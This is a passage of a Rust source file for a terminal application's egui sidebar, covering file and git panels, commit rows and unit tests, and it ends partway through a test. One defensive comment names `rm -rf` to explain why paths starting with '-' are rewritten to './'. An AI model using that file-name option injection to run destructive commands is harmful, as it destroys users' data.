    pub fn toggle_view(&mut self, tab: Tab) {
        if self.open && self.tab == tab {
            self.open = false;
        } else {
            self.open = true;
            self.tab = tab;
        }
    }

    pub fn show_view(&mut self, tab: Tab) {
        self.open = true;
        self.tab = tab;
    }

    /// A text field in the panel has the keyboard, so keys must not also go to the shell.
    pub fn typing(&self) -> bool {
        self.typing || self.launchpad.typing
    }

    /// Opens the Launchpad with a new launcher for `dir` (default: the followed folder).
    pub fn new_launcher(&mut self, dir: Option<PathBuf>) {
        self.show_view(Tab::Launch);
        let dir = dir.or_else(|| self.cwd.clone());
        self.launchpad.new_draft(dir.as_deref());
    }

    /// Screenshot mode: sample agents in the AI view, in place of the real ones.
    pub fn agents_demo(&mut self, agents: Vec<crate::usage_ui::AgentPane>, data: HashMap<u32, crate::usage::PaneAgent>) {
        self.agents = agents;
        self.usage_ui.demo = Some(data);
    }

    /// What an agent's conversation has cost so far, from the usage snapshot `snap` (or screenshot mode's samples).
    pub fn agent_cost(&self, snap: Option<&crate::usage::Snapshot>, a: &crate::usage_ui::AgentPane) -> Option<String> {
        match &self.usage_ui.demo {
            Some(d) => crate::usage_ui::cost_in(d, a),
            None => crate::usage_ui::cost_in(&snap?.agents, a),
        }
    }

    /// Latest git/files snapshot of the followed folder (also used by the stage head's Changes count).
    pub fn snapshot(&self) -> Option<Arc<Snapshot>> {
        lock(&self.snap).clone().filter(|s| Some(&s.dir) == self.watching.as_ref())
    }

    pub fn follow(&mut self, cwd: Option<PathBuf>) {
        self.last_follow = Instant::now();
        self.usage.set_focus(cwd.clone());
        // A new cwd ends any browsing above it: the Explorer jumps back to the pane's folder.
        if cwd.is_some() && cwd != self.cwd {
            self.cwd = cwd.clone();
            if cwd != self.watching {
                self.watching = cwd;
                self.send_watch();
            }
        }
    }

    fn send_watch(&mut self) {
        let w = Watch {
            dir: self.watching.clone(),
            expanded: self.expanded.iter().chain(&self.extra_expanded).cloned().collect(),
            ..self.sent.clone()
        };
        self.sent = w.clone();
        let _ = self.tx.send(Req::Watch(w));
    }

    /// Re-sends the request when the Explorer settings changed.
    fn sync_settings(&mut self, cfg: &crate::config::Config) {
        if self.sent.extras != cfg.explorer_folders || self.sent.show_hidden != cfg.show_hidden {
            self.sent.extras = cfg.explorer_folders.clone();
            self.sent.show_hidden = cfg.show_hidden;
            self.send_watch();
        }
    }

    /// Starts adding an Explorer folder (panel button, command palette).
    pub fn start_adding(&mut self) {
        self.show_view(Tab::Files);
        self.adding.get_or_insert_with(String::new);
        self.adding_focus = true;
    }

    /// Path to type into the terminal: relative to the followed folder when possible.
    fn insert_text(base: &Path, abs: &Path) -> String {
        let p = abs.strip_prefix(base).map(|p| p.to_path_buf()).unwrap_or_else(|_| abs.to_path_buf());
        let p = p.to_string_lossy();
        // A name starting with `-` would be read as an option (`rm -rf`): `./-rf` is the same file.
        let p = if p.starts_with('-') { format!("./{p}") } else { p.into_owned() };
        format!("{} ", quote(&p))
    }

    /// What the right-click menu of every file and folder has, wherever it is listed. `root`: its project, for the
    /// path from there.
    fn path_menu(ui: &mut egui::Ui, base: &Path, root: Option<&Path>, abs: &Path, is_dir: bool, actions: &mut Vec<UiAction>) {
        let mut item = |ui: &mut egui::Ui, label: &str, act: UiAction| {
            if ui.button(label).clicked() {
                actions.push(act);
                ui.close_menu();
            }
        };
        let p = || abs.to_path_buf();
        if is_dir {
            item(ui, "Open in the file manager", UiAction::OpenExternal(p()));
            item(ui, "Open a terminal here", UiAction::Terminal(p()));
        } else {
            item(ui, "View", UiAction::ViewAt(p(), None));
            item(ui, "Edit", UiAction::Edit(p(), None));
            item(ui, "Open with its program", UiAction::OpenExternal(p()));
            item(ui, "Open its folder in the file manager", UiAction::ShowInFolder(p()));
            match root {
                // (Listed outside the tree: the way to it there.)
                None => item(ui, "Show in the Explorer", UiAction::Reveal(p())),
                Some(_) => item(ui, "Open a terminal in its folder", UiAction::Terminal(abs.parent().unwrap_or(abs).to_path_buf())),
            }
        }
        ui.separator();
        item(ui, "Insert path into the terminal", UiAction::Insert(Self::insert_text(base, abs)));
        item(ui, "Copy path", UiAction::Copy(abs.to_string_lossy().into_owned()));
        if let Some(rel) = root.and_then(|r| abs.strip_prefix(r).ok()).filter(|r| !r.as_os_str().is_empty()) {
            item(ui, "Copy path from the project", UiAction::Copy(rel.to_string_lossy().into_owned()));
        }
    }

    // ------------------------------------------------------------------------------- panel UI

    /// Every frame, before the panel's contents and whether or not a layout shows them: a file the worker loaded for the
    /// viewer, the chip of a file being dragged, the settings the panel follows, and a new project's tree starting
    /// collapsed. `typing` is set again by whichever of the panel's fields has the keyboard.
    pub fn begin(&mut self, ctx: &egui::Context, theme: &Theme, cfg: &crate::config::Config) {
        self.typing = false;
        self.launchpad.typing = false;
        self.take_loaded();
        self.take_done();
        self.drag_chip(ctx, theme);
        self.ex.drop_dir = None;
        self.sync_settings(cfg);
        self.shown = self.snapshot();
        if let Some(s) = &self.shown {
            if self.watched_root.as_ref() != Some(&s.root) {
                // New project: start with a collapsed tree.
                self.watched_root = Some(s.root.clone());
                self.fold_all();
            }
        }
    }

    /// The panel's contents in `ui`: the view's heading and its buttons, then the view (`Tab`). `runs` is what each
    /// Launchpad launcher's pane is doing; `hist` is the History. Clicks that the app carries out go to `actions`.
    pub fn panel_ui(&mut self, ui: &mut egui::Ui, theme: &Theme, cfg: &mut crate::config::Config, runs: &crate::launchpad::Statuses, hist: &crate::history::History, actions: &mut Vec<UiAction>) {
        let snap = self.shown.clone();
        let (title, count) = match self.tab {
            Tab::Changes => ("SOURCE CONTROL", snap.as_ref().and_then(|s| s.git.as_ref()).map(|g| g.changes.len())),
            Tab::Files => ("EXPLORER", None),
            Tab::Launch => ("LAUNCHPAD", Some(runs.values().filter(|s| s.busy()).count())),
            Tab::History => ("HISTORY", None),
            Tab::Ai => ("AI USAGE", None),
        };
        ui.horizontal(|ui| {
            ui.label(RichText::new(title).size(11.0).strong().color(theme.muted));
            if let Some(n) = count.filter(|&n| n > 0) {
                ui.label(RichText::new(format!(" {n} ")).size(10.5).color(theme.bar).background_color(theme.accent));
            }
            ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                if crate::icons::button(ui, crate::icons::Icon::Close, 22.0, theme.muted, theme.header, false, Id::new("s-term-sb-close"))
                    .on_hover_text("Hide panel (Ctrl+Shift+B)")
                    .clicked()
                {
                    self.open = false;
                }
                if self.tab == Tab::Files {
                    self.explorer_tools(ui, theme, snap.as_deref(), cfg);
                }
                if self.tab == Tab::History
                    && !hist.entries.is_empty()
                    && crate::icons::button(ui, crate::icons::Icon::Trash, 22.0, theme.muted, theme.header, self.history_ui.confirm_clear, Id::new("s-term-sb-hist-clear"))
                        .on_hover_text("Clear history")
                        .clicked()
                {
                    self.history_ui.confirm_clear = !self.history_ui.confirm_clear;
                }
                if self.tab == Tab::Launch
                    && crate::icons::button(ui, crate::icons::Icon::Plus, 22.0, theme.muted, theme.header, self.launchpad.editing_new(), Id::new("s-term-sb-launch-add"))
                        .on_hover_text("New launcher")
                        .clicked()
                {
                    if self.launchpad.editing_new() {
                        self.launchpad.close_editor();
                    } else {
                        self.launchpad.new_draft(self.cwd.as_deref());
                    }
                }
            });
        });
        ui.add_space(8.0);
        actions.append(&mut self.later);

        if self.tab == Tab::Ai {
            let usage = self.usage.snapshot();
            egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                match crate::usage_ui::tab(ui, theme, usage.as_deref(), &mut self.usage_ui, cfg, &self.agents, self.focused_pane) {
                    Some(crate::usage_ui::Pick::Go(a)) => actions.push(UiAction::FocusPane(a.window, a.pane)),
                    None => {}
                }
            });
            return;
        }
        if self.tab == Tab::Files {
            self.files(ui, theme, snap.as_deref(), cfg, actions);
            return;
        }
        if self.tab == Tab::Launch {
            let cwd = self.cwd.clone();
            egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                crate::launchpad::panel(ui, theme, &mut self.launchpad, cfg, runs, cwd.as_deref(), actions);
            });
            return;
        }
        if self.tab == Tab::History {
            egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                crate::history::panel(ui, theme, &mut self.history_ui, hist, actions);
            });
            return;
        }
        let Some(snap) = snap else {
            ui.add_space(20.0);
            ui.vertical_centered(|ui| ui.label(RichText::new("Loading…").color(theme.muted)));
            return;
        };
        self.header(ui, theme, &snap);
        ui.add_space(10.0);
        egui::ScrollArea::vertical().auto_shrink(false).show(ui, |ui| self.changes(ui, theme, &snap, actions));
    }

    /// Every frame, after the panel's contents: a drag that was let go goes where it was let go, whether or not the row
    /// it began on is still there.
    pub fn end(&mut self, ctx: &egui::Context, actions: &mut Vec<UiAction>) {
        self.settle_drag(ctx, actions);
    }

    /// Project card: folder icon, name, branch chip, path.
    fn header(&self, ui: &mut egui::Ui, theme: &Theme, snap: &Snapshot) {
        let name = snap.root.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| "/".into());
        let home = std::env::var("HOME").unwrap_or_default();
        let mut shown = snap.dir.to_string_lossy().into_owned();
        if !home.is_empty() && shown.starts_with(&home) {
            shown = format!("~{}", &shown[home.len()..]);
        }
        crate::usage_ui::card(ui, theme, |ui| {
            ui.horizontal(|ui| {
                let (r, _) = ui.allocate_exact_size(vec2(30.0, 30.0), Sense::hover());
                ui.painter().rect_filled(r, 8.0, theme.header_focused);
                crate::icons::draw(ui.painter(), crate::icons::Icon::Folder, crate::icons::center_rect(r.center(), 16.0), theme.accent);
                ui.vertical(|ui| {
                    ui.label(RichText::new(name).size(14.0).strong().color(theme.text));
                    ui.label(RichText::new(shown).monospace().size(10.5).color(theme.muted));
                });
            });
            if let Some(g) = &snap.git {
                ui.add_space(6.0);
                Self::branch_line(ui, theme, g);
            }
        });
    }

    /// The branch, how far it is from its remote, and how many files changed.
    fn branch_line(ui: &mut egui::Ui, theme: &Theme, g: &GitInfo) {
        // Right side (change count, ahead/behind) is placed first; the branch gets the space that's
        // left and ends in "…" when it doesn't fit, so a long branch name never runs into it.
        let (r, resp) = ui.allocate_exact_size(vec2(ui.available_width(), 18.0), Sense::hover());
        let p = ui.painter();
        let cy = r.center().y;
        let n = g.changes.len();
        let (txt, col) = if n == 0 { ("clean".to_string(), c32(theme.palette[2])) } else { (format!("{n} changed"), c32(theme.palette[3])) };
        let rg = p.layout_no_wrap(txt, FontId::proportional(11.0), col);
        let mut x = r.max.x - rg.size().x;
        p.galley(pos2(x, cy - rg.size().y / 2.0), rg, col);
        let mut ab = Vec::new();
        if g.ahead > 0 {
            ab.push(format!("↑{}", g.ahead));
        }
        if g.behind > 0 {
            ab.push(format!("↓{}", g.behind));
        }
        if !ab.is_empty() {
            let ag = p.layout_no_wrap(ab.join(" "), FontId::monospace(11.5), theme.muted);
            x -= ag.size().x + 8.0;
            p.galley(pos2(x, cy - ag.size().y / 2.0), ag, theme.muted);
        }
        crate::icons::draw(p, crate::icons::Icon::Git, crate::icons::center_rect(pos2(r.min.x + 7.0, cy), 14.0), theme.accent2);
        let mut job = egui::text::LayoutJob::simple_singleline(g.branch.clone(), FontId::monospace(12.0), theme.accent2);
        job.wrap = egui::text::TextWrapping { max_width: (x - 12.0 - (r.min.x + 20.0)).max(10.0), max_rows: 1, break_anywhere: true, overflow_character: Some('…') };
        let bg = p.layout_job(job);
        p.galley(pos2(r.min.x + 20.0, cy - bg.size().y / 2.0), bg, theme.accent2);
        resp.on_hover_text(&g.branch);
    }

    fn section(ui: &mut egui::Ui, theme: &Theme, text: &str) {
        ui.add_space(8.0);
        ui.label(RichText::new(text).monospace().size(10.5).color(theme.muted));
        ui.add_space(2.0);
    }

    /// One list row; returns its response. `paint` draws the content inside the row rect.
    fn row(ui: &mut egui::Ui, theme: &Theme, id: Id, on: bool, paint: impl FnOnce(&egui::Painter, Rect)) -> egui::Response {
        let (_, rect) = ui.allocate_space(vec2(ui.available_width(), ROW_H));
        Self::row_at(ui, theme, rect, id, on, paint)
    }

    /// A list row in `rect`; `on`: picked.
    fn row_at(ui: &mut egui::Ui, theme: &Theme, rect: Rect, id: Id, on: bool, paint: impl FnOnce(&egui::Painter, Rect)) -> egui::Response {
        // Stable id (not a positional one) so a drag survives the tree refreshing under it.
        let resp = ui.interact(rect, id.with("row"), CLICK_DRAG);
        let hover = ui.ctx().animate_bool_with_time(id, resp.hovered(), 0.1);
        if on {
            ui.painter().rect_filled(rect, 5.0, lerp_color(theme.header_focused.gamma_multiply(0.8), theme.header_focused, hover));
        } else if hover > 0.0 {
            ui.painter().rect_filled(rect, 5.0, lerp_color(Color32::TRANSPARENT, theme.header, hover));
        }
        let clip = rect.intersect(ui.clip_rect());
        paint(&ui.painter().with_clip_rect(clip), rect);
        resp
    }

    fn changes(&mut self, ui: &mut egui::Ui, theme: &Theme, snap: &Snapshot, actions: &mut Vec<UiAction>) {
        let Some(g) = &snap.git else {
            ui.add_space(12.0);
            ui.label(RichText::new("Not a git repository.\nThe Files tab still works.").color(theme.muted));
            return;
        };
        if g.changes.is_empty() {
            ui.add_space(12.0);
            ui.vertical_centered(|ui| ui.label(RichText::new("✓ Working tree clean").color(c32(theme.palette[2]))));
        }
        // Names in the interface's face; the badges, counts and ages stay monospace, as figures.
        let font = FontId::proportional(13.0);
        let small = FontId::monospace(11.0);
        let mut open = None;
        let mut stage_req: Option<(String, bool)> = None;
        for c in &g.changes {
            let (when, age) = ago(c.mtime);
            let recent = (1.0 - age / RECENT_SECS).clamp(0.0, 1.0);
            let (dir, name) = match c.rel.rsplit_once('/') {
                Some((d, n)) => (format!("{d}/"), n.to_string()),
                None => (String::new(), c.rel.clone()),
            };
            let resp = Self::row(ui, theme, Id::new(("s-term-ch", &c.rel)), self.view.doc.as_ref().is_some_and(|d| d.abs == snap.root.join(&c.rel)), |p, r| {
                let kc = c.kind.color(theme);
                let badge = Rect::from_min_size(pos2(r.min.x + 6.0, r.center().y - 8.0), vec2(16.0, 16.0));
                p.rect_filled(badge, 4.0, kc.gamma_multiply(0.18));
                p.text(badge.center(), Align2::CENTER_CENTER, c.kind.badge(), small.clone(), kc);
                if c.staged {
                    p.circle_filled(pos2(badge.max.x, badge.min.y + 1.0), 2.5, c32(theme.palette[2]));
                }

                // Right side: +adds −dels and age.
                let mut x = r.max.x - 6.0;
                let rr = p.text(pos2(x, r.center().y), Align2::RIGHT_CENTER, &when, small.clone(), lerp_color(theme.muted, theme.accent, recent));
                x = rr.min.x - 8.0;
                if let Some(d) = c.dels.filter(|&d| d > 0) {
                    let rr = p.text(pos2(x, r.center().y), Align2::RIGHT_CENTER, format!("−{d}"), small.clone(), c32(theme.palette[1]));
                    x = rr.min.x - 4.0;
                }
                if let Some(a) = c.adds.filter(|&a| a > 0) {
                    let rr = p.text(pos2(x, r.center().y), Align2::RIGHT_CENTER, format!("+{a}"), small.clone(), c32(theme.palette[2]));
                    x = rr.min.x - 4.0;
                }

                let text_clip = p.with_clip_rect(Rect::from_min_max(r.min, pos2(x - 4.0, r.max.y)));
                // The name keeps what room there is, cut with "…"; its folder takes what is left, losing its start.
                let room = x - 4.0 - (badge.max.x + 8.0);
                let name = s_style::chrome::elide_title(p, &name, &font, room);
                let nr = text_clip.text(pos2(badge.max.x + 8.0, r.center().y), Align2::LEFT_CENTER, name, font.clone(), theme.text);
                if !dir.is_empty() && x - 4.0 - (nr.max.x + 6.0) > 24.0 {
                    let dir = s_style::chrome::elide_title(p, &format!("/{dir}"), &small, x - 4.0 - (nr.max.x + 6.0));
                    text_clip.text(pos2(nr.max.x + 6.0, r.center().y), Align2::LEFT_CENTER, dir.strip_prefix('/').unwrap_or(&dir), small.clone(), theme.muted);
                }
                if recent > 0.0 {
                    p.circle_filled(pos2(r.min.x + 2.0, r.center().y), 2.5, theme.accent.gamma_multiply(recent));
                }
            });
            let tip = if c.staged && c.unstaged {
                format!("{}  ·  staged + unstaged  ·  right-click to stage/unstage", c.rel)
            } else if c.staged {
                format!("{}  ·  staged  ·  right-click to unstage", c.rel)
            } else {
                format!("{}  ·  right-click to stage", c.rel)
            };
            let resp = resp.on_hover_text(tip);
            if resp.clicked() {
                open = Some(c);
            }
            if resp.middle_clicked() {
                actions.push(UiAction::Insert(Self::insert_text(&snap.dir, &snap.root.join(&c.rel))));
            }
            self.drag_source(&resp, &snap.root.join(&c.rel));
            resp.context_menu(|ui| {
                if c.unstaged && ui.button("Stage file  (git add)").clicked() {
                    stage_req = Some((c.rel.clone(), true));
                    ui.close_menu();
                }
                if c.staged && ui.button("Unstage file").clicked() {
                    stage_req = Some((c.rel.clone(), false));
                    ui.close_menu();
                }
                ui.separator();
                Self::path_menu(ui, &snap.dir, None, &snap.root.join(&c.rel), false, actions);
            });
        }
        if let Some((rel, stage)) = stage_req {
            let _ = self.tx.send(Req::GitStage { root: snap.root.clone(), rel, stage });
        }
        if let Some(c) = open {
            self.open_diff(&snap.root, c);
        }
        if g.truncated {
            ui.label(RichText::new(format!("… showing first {MAX_CHANGES}")).color(theme.muted));
        }

        if !g.commits.is_empty() {
            Self::section(ui, theme, "RECENT COMMITS");
            for c in &g.commits {
                Self::commit_row(ui, theme, c, actions);
            }
        }
    }

    /// Two-line commit row: avatar, subject, then author · hash · age, with an AI badge.
    fn commit_row(ui: &mut egui::Ui, theme: &Theme, c: &Commit, actions: &mut Vec<UiAction>) {
        let (r, resp) = ui.allocate_exact_size(vec2(ui.available_width(), 38.0), CLICK);
        let hover = ui.ctx().animate_bool_with_time(Id::new(("s-term-commit", &c.hash)), resp.hovered(), 0.1);
        if hover > 0.0 {
            ui.painter().rect_filled(r, 5.0, lerp_color(Color32::TRANSPARENT, theme.header, hover));
        }
        let p = ui.painter().with_clip_rect(r);
        let small = FontId::monospace(11.0);
        let col = author_color(&c.author);

        let ac = pos2(r.min.x + 16.0, r.center().y);
        p.circle_filled(ac, 11.0, col.gamma_multiply(0.25));
        p.circle_stroke(ac, 11.0, egui::Stroke::new(1.0_f32, col.gamma_multiply(0.7)));
        p.text(ac, Align2::CENTER_CENTER, initials(&c.author), FontId::proportional(10.5), col);
        if let Some(agent) = c.agent() {
            // Badge on the avatar's corner (Clawd is wider than tall).
            match agent {
                Agent::Claude => {
                    let bc = ac + vec2(10.0, 8.0);
                    p.rect_filled(Rect::from_center_size(bc, vec2(20.0, 14.0)), 4.0, theme.bar);
                    crate::usage_ui::claude_icon(&p, bc, 4.0);
                }
                Agent::Gemini => {
                    let bc = ac + vec2(8.5, 8.0);
                    p.circle_filled(bc, 6.0, theme.bar);
                    crate::usage_ui::gemini_icon(&p, bc, 5.0);
                }
            }
        }

        let x = r.min.x + 34.0;
        let top = r.min.y + 11.0;
        let bottom = r.min.y + 27.0;
        let wr = p.text(pos2(r.max.x - 6.0, top), Align2::RIGHT_CENTER, short_age(&c.when), small.clone(), theme.muted);
        // The subject is prose: the interface's face, cut with "…" before the age.
        let font = FontId::proportional(13.0);
        let subject = s_style::chrome::elide_title(&p, &c.subject, &font, wr.min.x - 8.0 - x);
        p.with_clip_rect(Rect::from_min_max(r.min, pos2(wr.min.x - 6.0, r.max.y))).text(pos2(x, top), Align2::LEFT_CENTER, subject, font, theme.text);
        let ar = p.text(pos2(x, bottom), Align2::LEFT_CENTER, &c.author, FontId::proportional(11.5), col);
        let mut tail = format!("  {}", c.hash);
        if !c.coauthors.is_empty() {
            let names: Vec<&str> = c.coauthors.iter().map(|a| a.split(" <").next().unwrap_or(a)).collect();
            tail = format!(" + {}{tail}", names.join(", "));
        }
        p.text(pos2(ar.max.x, bottom), Align2::LEFT_CENTER, tail, small, theme.muted);

        let resp = resp.on_hover_ui(|ui| {
            ui.label(RichText::new(&c.subject).strong());
            ui.label(RichText::new(format!("{} <{}>", c.author, c.email)).color(col));
            for a in &c.coauthors {
                ui.label(RichText::new(format!("Co-authored-by: {a}")).color(theme.muted));
            }
            ui.label(RichText::new(format!("{} · {} ({})", c.hash, c.date, c.when)).monospace().color(theme.muted));
            ui.label(RichText::new("Middle-click: insert hash · right-click: copy").size(10.5).color(theme.muted));
        });
        if resp.middle_clicked() {
            actions.push(UiAction::Insert(format!("{} ", c.hash)));
        }
        resp.context_menu(|ui| {
            if ui.button("Insert hash into terminal").clicked() {
                actions.push(UiAction::Insert(format!("{} ", c.hash)));
                ui.close_menu();
            }
            if ui.button("Copy hash").clicked() {
                actions.push(UiAction::Copy(c.hash.clone()));
                ui.close_menu();
            }
            if ui.button("Copy author").clicked() {
                actions.push(UiAction::Copy(format!("{} <{}>", c.author, c.email)));
                ui.close_menu();
            }
        });
    }
}

#[cfg(test)]
mod tests {
    /// A folder that shows nothing says why, instead of an empty panel.
    #[test]
    fn an_empty_tree_says_why() {
        use explorer::empty_note;
        assert_eq!(empty_note(0, 0), Some("This folder is empty"));
        assert_eq!(empty_note(3, 0), Some("Only files git ignores are here. Settings → Explorer → Hide ignored files shows them."));
        assert_eq!(empty_note(3, 1), None);
    }

    /// A Markdown file with a code line or table row wider than the viewer scrolls sideways in it: it must not
    /// widen the card, or egui moves the card's Area left until it fits the window, over the roster.
    #[test]
    fn wide_markdown_stays_in_its_card() {
        let ctx = egui::Context::default();
        let mut cache = egui_commonmark::CommonMarkCache::default();
        let wide = "x".repeat(400);
        let md = format!("# Title\n\nSome text.\n\n```\n{wide}\n```\n\n| a | b |\n|---|---|\n| {wide} | {wide} |\n");
        let screen = Rect::from_min_size(pos2(0.0, 0.0), vec2(1200.0, 800.0));
        let mut used = Rect::NOTHING;
        for _ in 0..3 {
            let input = egui::RawInput { screen_rect: Some(screen), ..Default::default() };
            let _ = ctx.run(input, |ctx| {
                egui::Area::new(Id::new("card")).fixed_pos(pos2(100.0, 50.0)).show(ctx, |ui| {
                    ui.set_min_size(vec2(500.0, 400.0));
                    ui.set_max_size(vec2(500.0, 400.0));
                    viewer::markdown(ui, &Theme::preset("graphite"), &mut cache, &md, Path::new("a.md"), None);
                    used = ui.min_rect();
                });
            });
        }
        assert!(used.width() <= 500.5 && used.min.x >= 99.5, "the card grew to {used:?}");
    }

    use super::*;

    /// Everything the worker can be asked for.
    fn all_of() -> Watch {
        Watch { show_hidden: true, files: true, ..Default::default() }
    }

    #[test]
    fn viewer_selection() {
        let v = classify(["fn main() {", "    let x = 1;", "}"].into_iter().map(String::from), false);
        assert_eq!(sel_text(&v, Some(((0, 3), (0, 7)))).as_deref(), Some("main"));
        assert_eq!(sel_text(&v, Some(((1, 8), (0, 10)))).as_deref(), Some("{\n    let "));
        assert_eq!(sel_text(&v, Some(((1, 2), (1, 2)))), None);
        assert_eq!(word_at("    let x_y = 1;", 10), (8, 11));
        assert_eq!(word_at("ab", 9), (0, 2));
    }

    #[test]
    fn branch_header() {
        assert_eq!(parse_branch("main...origin/main [ahead 2, behind 1]"), ("main".into(), 2, 1));
        assert_eq!(parse_branch("No commits yet on main"), ("main".into(), 0, 0));
        assert_eq!(parse_branch("feature"), ("feature".into(), 0, 0));
    }

    #[test]
    fn change_kinds() {
        assert!(ChangeKind::from_xy('?', '?') == ChangeKind::Untracked);
        assert!(ChangeKind::from_xy(' ', 'M') == ChangeKind::Modified);
        assert!(ChangeKind::from_xy('A', ' ') == ChangeKind::Added);
        assert!(ChangeKind::from_xy('U', 'U') == ChangeKind::Conflict);
    }

    #[test]
    fn real_repo_snapshot() {
        let dir = std::env::temp_dir().join(format!("s-term-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("src")).unwrap();
        let sh = |args: &[&str]| {
            assert!(Command::new("git").arg("-C").arg(&dir).args(args).output().unwrap().status.success(), "{args:?}");
        };
        sh(&["init", "-q", "-b", "main"]);
        sh(&["config", "user.email", "t@t"]);
        sh(&["config", "user.name", "t"]);
        std::fs::write(dir.join("src/a.rs"), "one\ntwo\n").unwrap();
        std::fs::write(dir.join(".gitignore"), "target/\n").unwrap();
        sh(&["add", "."]);
        sh(&["commit", "-q", "-m", "first commit"]);
        std::fs::write(dir.join("src/a.rs"), "one\nTWO\nthree\n").unwrap();
        std::fs::write(dir.join("new file.txt"), "x\ny\n").unwrap();
        std::fs::create_dir_all(dir.join("target")).unwrap();

        let snap = build_snapshot(&dir.join("src"), &all_of());
        assert_eq!(snap.root.canonicalize().unwrap(), dir.canonicalize().unwrap());
        let g = snap.git.as_ref().unwrap();
        assert_eq!(g.branch, "main");
        let a = g.changes.iter().find(|c| c.rel == "src/a.rs").unwrap();
        assert!(a.kind == ChangeKind::Modified && a.adds == Some(2) && a.dels == Some(1));
        let n = g.changes.iter().find(|c| c.rel == "new file.txt").unwrap();
        assert!(n.kind == ChangeKind::Untracked && n.adds == Some(2));
        assert_eq!(g.commits[0].subject, "first commit");
        assert!(g.ignored.iter().any(|p| p.ends_with("target")));
        assert!(g.dirty.contains(&snap.root.join("src")) && !g.dirty.contains(&snap.root));
        assert!(snap.all_files.contains(&snap.root.join("new file.txt")) && snap.all_files.contains(&snap.root.join("src/a.rs")));
        assert!(snap.tree[&snap.root].iter().any(|e| e.name == "src" && e.is_dir));

        std::fs::write(dir.join("b.txt"), "b\n").unwrap();
        sh(&["add", "b.txt"]);
        sh(&["commit", "-q", "-m", "add b", "-m", "Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"]);
        let g2 = git_info(&dir).unwrap();
        assert_eq!(g2.commits[0].subject, "add b");
        assert_eq!(g2.commits[0].author, "t");
        assert_eq!(g2.commits[0].coauthors, vec!["Claude Opus 5.5 <noreply@anthropic.com>".to_string()]);
        assert!(g2.commits[0].agent() == Some(Agent::Claude));
        assert!(g2.commits[1].agent().is_none());

        let d = load_diff(&snap.root, "src/a.rs", false);
        assert_eq!((d.adds, d.dels), (2, 1));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn commit_parsing() {
        let raw = "abc123\x1fAdd panel\x1f2 hours ago\x1f2026-11-24 08:00\x1fSeb Paroc\x1fseb@x\x1fClaude Opus 5.5 <noreply@anthropic.com>";
        let c = parse_commit(raw).unwrap();
        assert_eq!(c.author, "Seb Paroc");
        assert_eq!(c.coauthors, vec!["Claude Opus 5.5 <noreply@anthropic.com>".to_string()]);
        assert!(c.agent() == Some(Agent::Claude));
        assert_eq!(initials("Seb Paroc"), "SP");
        assert_eq!(short_age("46 minutes ago"), "46m");
        assert_eq!(short_age("2 years, 3 months ago"), "2y");
        let plain = parse_commit("a\x1fs\x1fw\x1fd\x1fAna\x1fa@b\x1f").unwrap();
        assert!(plain.agent().is_none() && plain.coauthors.is_empty());
    }

    #[test]
    fn image_preview() {
        let path = std::env::temp_dir().join(format!("s-term-img-{}.png", std::process::id()));
        image::RgbaImage::from_pixel(3, 2, image::Rgba([255, 0, 0, 128])).save(&path).unwrap();
        assert!(is_image(&path) && !is_image(Path::new("a.rs")));
        let v = load_preview(&path);
        assert_eq!(v.dims(), (3, 2));
        let img = v.image.expect("decoded");
        assert_eq!(img.size, [3, 2]);
        let _ = std::fs::remove_file(&path);
    }

    /// Drives a real egui frame loop: press on an Explorer row, drag across the window, release.
    #[test]
    fn drag_file_out_of_explorer() {
        use egui::{Event, PointerButton, RawInput};
        let dir = std::env::temp_dir().join(format!("s-term-dnd-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("pic.png");
        std::fs::write(&file, b"x").unwrap();

        let ctx = egui::Context::default();
        let theme = Theme::preset("graphite");
        let mut cfg = crate::config::Config::default();
        let mut sb = Sidebar::new(ctx.clone());
        sb.show_view(Tab::Files);
        sb.follow(Some(dir.clone()));
        let t0 = Instant::now();
        while sb.snapshot().is_none() {
            assert!(t0.elapsed() < Duration::from_secs(10), "no snapshot");
            std::thread::sleep(Duration::from_millis(20));
        }

        let screen = Rect::from_min_size(pos2(0.0, 0.0), vec2(1200.0, 800.0));
        let mut all = Vec::new();
        let mut frame = |events: Vec<Event>, all: &mut Vec<UiAction>| {
            let input = RawInput { screen_rect: Some(screen), events, ..Default::default() };
            // The panel as `STerm::regions` holds it: `begin`, the contents in a side panel, `end`.
            let _ = ctx.run(input, |ctx| {
                sb.begin(ctx, &theme, &cfg);
                egui::SidePanel::left("s-term-sidebar").default_width(340.0).show(ctx, |ui| sb.panel_ui(ui, &theme, &mut cfg, &Default::default(), &Default::default(), all));
                sb.end(ctx, all);
            });
        };
        for _ in 0..5 {
            frame(vec![], &mut all); // let the side panel open and lay out
        }
        let row = ctx.read_response(Id::new(("s-term-tree", &file)).with("row")).expect("row for pic.png").rect.center();
        let target = pos2(900.0, 400.0);
        let btn = |pos, pressed| Event::PointerButton { pos, button: PointerButton::Primary, pressed, modifiers: Default::default() };
        frame(vec![Event::PointerMoved(row)], &mut all);
        frame(vec![btn(row, true)], &mut all);
        for i in 1..=10 {
            frame(vec![Event::PointerMoved(row + (target - row) * (i as f32 / 10.0))], &mut all);
        }
        frame(vec![btn(target, false)], &mut all);
        frame(vec![], &mut all);

        let drops: Vec<_> = all.iter().filter_map(|a| match a { UiAction::Drop(p, pos) => Some((p.clone(), *pos)), _ => None }).collect();
        assert_eq!(drops.len(), 1, "expected exactly one drop");
        assert_eq!(drops[0].0, [file]);
        assert!((drops[0].1 - target).length() < 1.0);
        assert!(sb.dragging().is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn quoting() {
        assert_eq!(quote("src/main.rs"), "src/main.rs");
        assert_eq!(quote("my file.txt"), "'my file.txt'");
    }

    #[test]
    fn git_gives_up_on_a_folder_that_never_answers() {
        // A FIFO where git reads its exclude file: git waits for a writer forever.
        let dir = std::env::temp_dir().join(format!("s-term-fifo-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
